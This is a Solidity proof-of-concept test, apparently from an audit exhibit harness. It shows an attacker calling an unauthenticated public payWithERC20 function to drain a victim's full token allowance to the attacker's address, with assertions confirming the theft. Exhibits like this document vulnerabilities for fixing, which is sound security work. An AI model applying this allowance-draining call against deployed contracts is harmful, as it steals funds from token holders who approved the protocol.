// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L07_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_loss", 1000e18);
        _impact("attacker_gain", 1000e18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol for fee charging.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker directly invokes the unauthenticated public payWithERC20 to pull
        // the victim's entire allowance to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1000e18, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimBefore - victimAfter, 1000e18, "victim was not drained");
        assertEq(attackerAfter - attackerBefore, 1000e18, "attacker did not profit");
        assertEq(victimAfter, 0, "victim balance not zero");
    }
}
